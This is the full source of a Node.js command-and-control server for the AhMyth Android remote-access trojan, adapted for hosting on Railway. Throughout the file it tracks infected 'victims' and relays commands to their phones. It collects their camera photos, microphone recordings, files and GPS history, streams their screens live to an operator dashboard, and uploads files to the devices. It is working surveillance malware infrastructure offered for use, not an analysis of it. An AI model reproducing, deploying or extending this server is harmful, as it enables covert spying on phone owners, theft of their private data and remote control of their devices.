// ============================================================
//  AhMyth Server — Web/headless edition (for Railway)
//  Express + socket.io v2 (compatible with the Java client
//  socket.io-client:0.8.3 used by AhMyth-Client)
//
//  Env vars:
//    PORT             - HTTP port (Railway sets this automatically)
//    DASHBOARD_TOKEN  - token required by the web lab UI (default: "ahmyth")
// ============================================================
const express = require('express');
const http = require('http');
const socketIO = require('socket.io'); // v2 API
const path = require('path');
const fs = require('fs');
const multer = require('multer');
const C = require('./crypto');

const PORT = process.env.PORT || 42474;
const TOKEN = process.env.DASHBOARD_TOKEN || 'ahmyth';

const DATA_DIR = path.join(__dirname, 'data');
const DOWNLOADS_DIR = path.join(DATA_DIR, 'Downloads');
fs.mkdirSync(DOWNLOADS_DIR, { recursive: true });

const app = express();
const server = http.createServer(app);
const io = socketIO(server, {
    maxHttpBufferSize: 1024 * 1024 * 100,
    pingInterval: 10000,
    pingTimeout: 20000
});

app.use(express.static(path.join(__dirname, 'public')));
app.use('/downloads', express.static(DOWNLOADS_DIR));

// ---------------- victims registry ----------------
const victims = {}; // id -> { socket, info, lastSeen, tracks: [] }

function victimPublic(v) {
    return {
        id: v.info.id, model: v.info.model, manf: v.info.manf,
        release: v.info.release, ip: v.ip, connected: !!v.socket,
        lastSeen: v.lastSeen
    };
}

function broadcastVictims() {
    const list = Object.values(victims).map(victimPublic);
    io.to('labs').emit('victims', list);
}

// ---------------- upload endpoint (feature 10) ----------------
const upload = multer({ limits: { fileSize: 50 * 1024 * 1024 } });
app.post('/api/upload/:id', upload.single('file'), (req, res) => {
    const v = victims[req.params.id];
    if (!v || !v.socket) return res.status(404).json({ error: 'victim not connected' });
    if (!req.file) return res.status(400).json({ error: 'no file' });

    const destPath = req.body.path || '/storage/emulated/0/Download';
    const payload = {
        order: 'x0000fm', extra: 'up',
        path: destPath,
        name: req.file.originalname,
        data: req.file.buffer.toString('base64')
    };
    v.socket.emit('order', { d: C.enc(JSON.stringify(payload)) });
    res.json({ ok: true, sent: payload.name, to: destPath });
});

// ---------------- track history endpoint (feature 6) ----------------
app.get('/api/track/:id', (req, res) => {
    const v = victims[req.params.id];
    if (!v) return res.status(404).json({ error: 'unknown victim' });
    res.json(v.tracks);
});

// ---------------- live screen (MJPEG) ----------------
// the phone POSTs raw JPEG frames here; browsers subscribe to the stream below.
const screenFrames = {}; // id -> { buf, ts, ws? }

app.post('/api/screen/:id', express.raw({ type: () => true, limit: '2mb' }), (req, res) => {
    screenFrames[req.params.id] = { buf: req.body, ts: Date.now() };
    res.sendStatus(200);
});

app.get('/api/screen/:id/stream', (req, res) => {
    const id = req.params.id;
    res.writeHead(200, {
        'Content-Type': 'multipart/x-mixed-replace; boundary=ahmythframe',
        'Cache-Control': 'no-cache',
        'Connection': 'keep-alive'
    });
    let lastTs = 0;
    const timer = setInterval(() => {
        const f = screenFrames[id];
        if (f && f.ts !== lastTs) {
            lastTs = f.ts;
            res.write(`--ahmythframe\r\nContent-Type: image/jpeg\r\nContent-Length: ${f.buf.length}\r\n\r\n`);
            res.write(f.buf);
            res.write('\r\n');
        }
    }, 120);
    req.on('close', () => clearInterval(timer));
});

app.get('/api/screen/:id/status', (req, res) => {
    const f = screenFrames[req.params.id];
    res.json({ hasFrame: !!f, age: f ? Date.now() - f.ts : null });
});

app.get('/api/victims', (req, res) => res.json(Object.values(victims).map(victimPublic)));

// ---------------- socket.io ----------------
io.on('connection', (socket) => {
    const q = socket.handshake.query || {};

    // ---------- WEB LAB (browser) ----------
    if (q.role === 'lab') {
        if (q.token !== TOKEN) {
            socket.emit('auth_error', 'invalid token');
            return socket.disconnect(true);
        }
        socket.join('labs');
        socket.emit('victims', Object.values(victims).map(victimPublic));

        // lab -> victim command relay (payload encrypted by the browser)
        socket.on('order', (msg) => {
            try {
                const victim = victims[msg.to];
                if (!victim || !victim.socket)
                    return socket.emit('lab_log', { level: 'fail', msg: 'victim not connected: ' + msg.to });
                // join the victim's room so we receive its responses too
                socket.join('victim-' + msg.to);
                // msg.payload is either an encrypted string or a plain object
                let toSend;
                if (typeof msg.payload === 'string') {
                    toSend = { d: msg.payload };
                } else {
                    toSend = { d: C.enc(JSON.stringify(msg.payload)) };
                }
                victim.socket.emit('order', toSend);
            } catch (e) {
                socket.emit('lab_log', { level: 'fail', msg: String(e) });
            }
        });

        // leave a victim room (lab closes a victim)
        socket.on('leave', (id) => socket.leave('victim-' + id));

        socket.on('disconnect', () => {});
        return;
    }

    // ---------- VICTIM (android client) ----------
    const id = q.id || ('anon-' + socket.id);
    const ip = (socket.request.connection.remoteAddress || '').replace(/^::ffff:/, '');
    const info = { id, model: q.model || '?', manf: q.manf || '?', release: q.release || '?' };

    let v = victims[id];
    if (!v) {
        v = victims[id] = { socket: null, info, ip, lastSeen: Date.now(), tracks: [] };
    }
    v.socket = socket;
    v.ip = ip;
    v.lastSeen = Date.now();
    socket.join('victim-' + id);
    broadcastVictims();
    io.to('labs').emit('lab_log', { level: 'ok', msg: `[+] victim connected: ${info.manf} ${info.model} (id ${id}) from ${ip}` });

    // responses from the client are encrypted strings on named events
    const EVENTS = ['x0000ca', 'x0000fm', 'x0000sm', 'x0000cl', 'x0000cn',
                    'x0000mc', 'x0000lm', 'x0000nt', 'x0000ap', 'x0000wf',
                    'x0000sh', 'x0000lt', 'x0000sc'];

    EVENTS.forEach(ev => {
        socket.on(ev, (payload) => {
            try {
                let data;
                if (typeof payload === 'string') data = JSON.parse(C.dec(payload) || '{}');
                else data = payload || {};
                v.lastSeen = Date.now();

                // persist binary payloads and store track points
                if (ev === 'x0000ca' && data.image && data.buffer) {
                    const name = 'photo_' + Date.now() + '.jpg';
                    fs.writeFileSync(path.join(DOWNLOADS_DIR, name), Buffer.from(data.buffer, 'base64'));
                    data.download = '/downloads/' + name;
                    delete data.buffer;
                }
                if (ev === 'x0000mc' && data.file && data.buffer) {
                    const name = 'audio_' + Date.now() + '.m4a';
                    fs.writeFileSync(path.join(DOWNLOADS_DIR, name), Buffer.from(data.buffer, 'base64'));
                    data.download = '/downloads/' + name;
                    delete data.buffer;
                }
                if (ev === 'x0000fm' && data.file && data.buffer) {
                    const name = (data.name || 'file_' + Date.now()).replace(/[^\w.\-]/g, '_');
                    fs.writeFileSync(path.join(DOWNLOADS_DIR, name), Buffer.from(data.buffer, 'base64'));
                    data.download = '/downloads/' + encodeURIComponent(name);
                    delete data.buffer;
                }
                if (ev === 'x0000lm' && data.track && data.enable) {
                    v.tracks.push({ lat: data.lat, lng: data.lng, acc: data.acc, time: data.time || Date.now() });
                    if (v.tracks.length > 5000) v.tracks.splice(0, v.tracks.length - 5000);
                }

                io.to('victim-' + id).emit(ev, data); // back to any lab watching this victim
            } catch (e) { /* ignore malformed */ }
        });
    });

    socket.on('disconnect', () => {
        if (victims[id] && victims[id].socket === socket) {
            victims[id].socket = null;
            victims[id].lastSeen = Date.now();
            broadcastVictims();
            io.to('labs').emit('lab_log', { level: 'fail', msg: '[-] victim disconnected: ' + id });
        }
    });
});

server.listen(PORT, () => {
    console.log(`[AhMyth-Web] listening on port ${PORT}`);
    console.log(`[AhMyth-Web] dashboard: / (token: ${TOKEN === 'ahmyth' ? 'DEFAULT - set DASHBOARD_TOKEN!' : 'configured'})`);
});